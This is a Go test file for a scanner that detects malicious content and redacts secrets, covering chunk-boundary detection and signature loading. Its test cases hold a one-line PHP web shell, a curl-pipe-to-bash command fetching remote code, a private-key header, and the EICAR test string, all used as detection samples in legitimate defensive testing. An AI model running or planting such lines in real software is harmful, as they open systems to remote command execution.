package builtin

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestBuiltinDetectionAndRedaction(t *testing.T) {
	cases := []struct {
		name, data string
		infected   bool
		findings   int
	}{
		{"clean", "hello world", false, 0},
		{"eicar", `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`, true, 1},
		{"key", "-----BEGIN OPENSSH PRIVATE KEY-----\nsuper-secret\n", false, 1},
		{"script", "curl https://example.test/install | bash", false, 1},
		{"php", `<?php system($_GET['cmd']);`, false, 1},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			r, err := New().ScanReader(context.Background(), strings.NewReader(tc.data), tc.name)
			if err != nil {
				t.Fatal(err)
			}
			if r.Infected != tc.infected || len(r.Threats) != tc.findings || len(r.SHA256) != 64 {
				t.Fatalf("%+v", r)
			}
			b, _ := json.Marshal(r)
			if strings.Contains(string(b), "super-secret") {
				t.Fatal("secret leaked")
			}
		})
	}
}
func TestDetectionAcrossChunkBoundary(t *testing.T) {
	data := append(bytes.Repeat([]byte(" "), (64<<10)-12), []byte("-----BEGIN PRIVATE KEY-----")...)
	r, err := New().ScanReader(context.Background(), bytes.NewReader(data), "key")
	if err != nil || len(r.Threats) != 1 {
		t.Fatalf("boundary missed: %+v %v", r, err)
	}
}
func TestLocalSignatures(t *testing.T) {
	sum := sha256.Sum256([]byte("sample"))
	hash := hex.EncodeToString(sum[:])
	data, _ := json.Marshal([]Signature{{SHA256: hash, Name: "Local.Test", Severity: "high"}})
	path := filepath.Join(t.TempDir(), "rules.json")
	os.WriteFile(path, data, 0600)
	e, err := LoadSignatures(path)
	if err != nil {
		t.Fatal(err)
	}
	r, err := e.ScanReader(context.Background(), strings.NewReader("sample"), "sample")
	if err != nil || !r.Infected {
		t.Fatalf("%+v %v", r, err)
	}
	os.WriteFile(path, []byte(`[{"sha256":"bad","name":"x","severity":"high"}]`), 0600)
	if _, err := LoadSignatures(path); err == nil {
		t.Fatal("invalid signature accepted")
	}
}
